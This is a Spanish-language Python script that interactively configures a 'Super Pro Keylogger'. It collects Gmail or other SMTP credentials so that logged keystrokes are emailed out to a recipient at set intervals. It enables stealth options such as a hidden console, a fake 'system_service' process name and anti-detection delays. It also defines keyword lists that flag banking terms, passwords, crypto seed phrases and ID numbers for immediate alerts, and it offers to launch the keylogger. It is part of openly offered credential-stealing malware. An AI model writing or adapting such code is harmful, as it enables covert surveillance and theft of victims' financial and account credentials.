#!/usr/bin/env python3
"""
🔧 CONFIGURADOR RÁPIDO - Super Pro Keylogger
Herramienta de configuración interactiva profesional
"""

import json
import os
import getpass
import sys
from pathlib import Path

class KeyloggerConfigurator:
    """⚙️ Configurador profesional del keylogger"""
    
    def __init__(self):
        self.config_file = "config.json"
        self.default_config = {
            "email": {
                "smtp_server": "smtp.gmail.com",
                "smtp_port": 587,
                "email": "",
                "password": "",
                "recipient": ""
            },
            "email_interval": 300,
            "buffer_size": 1000,
            "stealth_mode": True,
            "sensitive_alert_immediate": True,
            "advanced_features": {
                "window_tracking": True,
                "screenshot_on_sensitive": False,
                "geo_location": False,
                "system_info": True
            },
            "sensitive_keywords": {
                "banking_terms": ["banco", "cuenta", "transferencia", "saldo", "tarjeta"],
                "password_terms": ["password", "contraseña", "clave", "pin", "usuario"],
                "crypto_terms": ["bitcoin", "wallet", "private key", "seed phrase", "crypto"],
                "personal_info": ["ssn", "dni", "cedula", "pasaporte", "licencia"]
            },
            "log_settings": {
                "max_log_size": "50MB",
                "log_retention_days": 30,
                "encrypt_logs": True,
                "compress_logs": True
            },
            "stealth_settings": {
                "hide_console": True,
                "run_as_service": False,
                "random_delays": True,
                "process_name_masking": "system_service"
            }
        }
    
    def print_header(self):
        """🎨 Mostrar header profesional"""
        print("=" * 60)
        print("🔧 SUPER PRO KEYLOGGER - CONFIGURADOR v2.0 🔧")
        print("=" * 60)
        print("🎯 Configuración rápida y profesional")
        print("💡 Presiona Enter para valores por defecto")
        print("=" * 60)
        print()
    
    def get_email_config(self):
        """📧 Configurar email"""
        print("📧 CONFIGURACIÓN DE EMAIL")
        print("-" * 30)
        
        # Servidor SMTP
        print("🌐 Servidores populares:")
        print("  1. Gmail (smtp.gmail.com:587)")
        print("  2. Outlook (smtp.live.com:587)")
        print("  3. Yahoo (smtp.mail.yahoo.com:587)")
        print("  4. Personalizado")
        print()
        
        choice = input("Selecciona servidor (1-4) [1]: ").strip()
        
        if choice == "2":
            self.default_config["email"]["smtp_server"] = "smtp.live.com"
        elif choice == "3":
            self.default_config["email"]["smtp_server"] = "smtp.mail.yahoo.com"
        elif choice == "4":
            server = input("Servidor SMTP: ").strip()
            port = input("Puerto [587]: ").strip()
            self.default_config["email"]["smtp_server"] = server
            self.default_config["email"]["smtp_port"] = int(port) if port else 587
        
        # Email origen
        email = input("📤 Email origen: ").strip()
        if email:
            self.default_config["email"]["email"] = email
        
        # Contraseña
        print()
        print("🔐 IMPORTANTE: Para Gmail, usa una 'Contraseña de Aplicación'")
        print("   1. Ve a myaccount.google.com")
        print("   2. Seguridad → Verificación en 2 pasos")
        print("   3. Contraseñas de aplicaciones")
        print("   4. Genera una para 'Keylogger Pro'")
        print()
        
        password = getpass.getpass("🔑 Contraseña/Contraseña de App: ").strip()
        if password:
            self.default_config["email"]["password"] = password
        
        # Email destino
        recipient = input("📥 Email destino (receptor de reportes): ").strip()
        if recipient:
            self.default_config["email"]["recipient"] = recipient
        
        print("✅ Configuración de email completa\n")
    
    def get_timing_config(self):
        """⏰ Configurar tiempos"""
        print("⏰ CONFIGURACIÓN DE TIEMPOS")
        print("-" * 30)
        
        print("📧 Intervalo de envío de emails:")
        print("  1. 1 minuto (muy frecuente)")
        print("  2. 5 minutos (recomendado)")
        print("  3. 15 minutos")
        print("  4. 30 minutos")
        print("  5. 1 hora")
        print("  6. Personalizado")
        
        choice = input("Selecciona intervalo (1-6) [2]: ").strip()
        
        intervals = {
            "1": 60,
            "2": 300,
            "3": 900,
            "4": 1800,
            "5": 3600
        }
        
        if choice in intervals:
            self.default_config["email_interval"] = intervals[choice]
        elif choice == "6":
            custom = input("Intervalo en segundos [300]: ").strip()
            self.default_config["email_interval"] = int(custom) if custom else 300
        
        # Buffer size
        print()
        buffer = input("📊 Tamaño del buffer (caracteres) [1000]: ").strip()
        if buffer:
            self.default_config["buffer_size"] = int(buffer)
        
        print("✅ Configuración de tiempos completa\n")
    
    def get_stealth_config(self):
        """🥷 Configurar modo stealth"""
        print("🥷 CONFIGURACIÓN STEALTH")
        print("-" * 30)
        
        # Modo stealth general
        stealth = input("🥷 Activar modo stealth? (y/n) [y]: ").strip().lower()
        self.default_config["stealth_mode"] = stealth != "n"
        
        if self.default_config["stealth_mode"]:
            # Ocultar consola
            hide = input("👻 Ocultar ventana de consola? (y/n) [y]: ").strip().lower()
            self.default_config["stealth_settings"]["hide_console"] = hide != "n"
            
            # Nombre de proceso falso
            process_name = input("🎭 Nombre de proceso falso [system_service]: ").strip()
            if process_name:
                self.default_config["stealth_settings"]["process_name_masking"] = process_name
            
            # Retrasos aleatorios
            delays = input("⏱️ Retrasos aleatorios anti-detección? (y/n) [y]: ").strip().lower()
            self.default_config["stealth_settings"]["random_delays"] = delays != "n"
        
        print("✅ Configuración stealth completa\n")
    
    def get_detection_config(self):
        """🔍 Configurar detección"""
        print("🔍 CONFIGURACIÓN DE DETECCIÓN")
        print("-" * 30)
        
        # Alerta inmediata
        immediate = input("🚨 Alerta inmediata para datos sensibles? (y/n) [y]: ").strip().lower()
        self.default_config["sensitive_alert_immediate"] = immediate != "n"
        
        # Tracking de ventanas
        window_track = input("🪟 Rastrear ventanas activas? (y/n) [y]: ").strip().lower()
        self.default_config["advanced_features"]["window_tracking"] = window_track != "n"
        
        # Screenshots (opcional)
        screenshots = input("📸 Capturar pantalla al detectar datos sensibles? (y/n) [n]: ").strip().lower()
        self.default_config["advanced_features"]["screenshot_on_sensitive"] = screenshots == "y"
        
        # Info del sistema
        sysinfo = input("🖥️ Incluir información del sistema? (y/n) [y]: ").strip().lower()
        self.default_config["advanced_features"]["system_info"] = sysinfo != "n"
        
        print("✅ Configuración de detección completa\n")
    
    def get_security_config(self):
        """🔐 Configurar seguridad"""
        print("🔐 CONFIGURACIÓN DE SEGURIDAD")
        print("-" * 30)
        
        # Encriptación
        encrypt = input("🔐 Encriptar logs? (y/n) [y]: ").strip().lower()
        self.default_config["log_settings"]["encrypt_logs"] = encrypt != "n"
        
        # Compresión
        compress = input("🗜️ Comprimir logs? (y/n) [y]: ").strip().lower()
        self.default_config["log_settings"]["compress_logs"] = compress != "n"
        
        # Retención
        retention = input("📅 Días de retención de logs [30]: ").strip()
        if retention:
            self.default_config["log_settings"]["log_retention_days"] = int(retention)
        
        print("✅ Configuración de seguridad completa\n")
    
    def save_config(self):
        """💾 Guardar configuración"""
        try:
            with open(self.config_file, 'w', encoding='utf-8') as f:
                json.dump(self.default_config, f, indent=2, ensure_ascii=False)
            
            print(f"✅ Configuración guardada en {self.config_file}")
            return True
        except Exception as e:
            print(f"❌ Error guardando configuración: {e}")
            return False
    
    def show_summary(self):
        """📋 Mostrar resumen"""
        print("📋 RESUMEN DE CONFIGURACIÓN")
        print("=" * 40)
        
        email_config = self.default_config["email"]
        print(f"📧 Email origen: {email_config['email']}")
        print(f"📥 Email destino: {email_config['recipient']}")
        print(f"⏰ Intervalo: {self.default_config['email_interval']} segundos")
        print(f"🥷 Modo stealth: {'✅' if self.default_config['stealth_mode'] else '❌'}")
        print(f"🚨 Alertas inmediatas: {'✅' if self.default_config['sensitive_alert_immediate'] else '❌'}")
        print(f"🔐 Logs encriptados: {'✅' if self.default_config['log_settings']['encrypt_logs'] else '❌'}")
        
        print("\n" + "=" * 40)
    
    def run_configuration(self):
        """🚀 Ejecutar configuración completa"""
        self.print_header()
        
        try:
            # Cargar configuración existente si existe
            if os.path.exists(self.config_file):
                print(f"📁 Configuración existente encontrada: {self.config_file}")
                load_existing = input("¿Cargar configuración existente? (y/n) [y]: ").strip().lower()
                
                if load_existing != "n":
                    with open(self.config_file, 'r', encoding='utf-8') as f:
                        self.default_config.update(json.load(f))
                    print("✅ Configuración existente cargada\n")
            
            # Configuraciones paso a paso
            self.get_email_config()
            self.get_timing_config()
            self.get_stealth_config()
            self.get_detection_config()
            self.get_security_config()
            
            # Mostrar resumen
            self.show_summary()
            
            # Confirmar guardado
            save = input("💾 ¿Guardar configuración? (y/n) [y]: ").strip().lower()
            if save != "n":
                if self.save_config():
                    print("\n🎉 ¡Configuración completada exitosamente!")
                    print("\n🚀 Para ejecutar el keylogger:")
                    print("   python3 keylogger_pro.py")
                    print("\n📖 Lee README.md para más información")
                else:
                    print("\n❌ Error guardando la configuración")
                    return False
            else:
                print("\n🚫 Configuración no guardada")
                return False
            
            return True
            
        except KeyboardInterrupt:
            print("\n\n🛑 Configuración cancelada por el usuario")
            return False
        except Exception as e:
            print(f"\n❌ Error durante la configuración: {e}")
            return False


def main():
    """🎯 Función principal"""
    print("🔥 Iniciando configurador de Super Pro Keylogger...")
    
    # Verificar que estamos en el directorio correcto
    if not os.path.exists("keylogger_pro.py"):
        print("❌ Error: keylogger_pro.py no encontrado")
        print("💡 Ejecuta este script desde el directorio del keylogger")
        sys.exit(1)
    
    configurator = KeyloggerConfigurator()
    
    if configurator.run_configuration():
        print("\n✅ ¡Configuración exitosa!")
        
        # Preguntar si quiere ejecutar ahora
        run_now = input("\n🚀 ¿Ejecutar keylogger ahora? (y/n) [n]: ").strip().lower()
        if run_now == "y":
            print("🔥 Iniciando keylogger...")
            os.system("python3 keylogger_pro.py")
    else:
        print("\n❌ Configuración fallida")
        sys.exit(1)


if __name__ == "__main__":
    main()
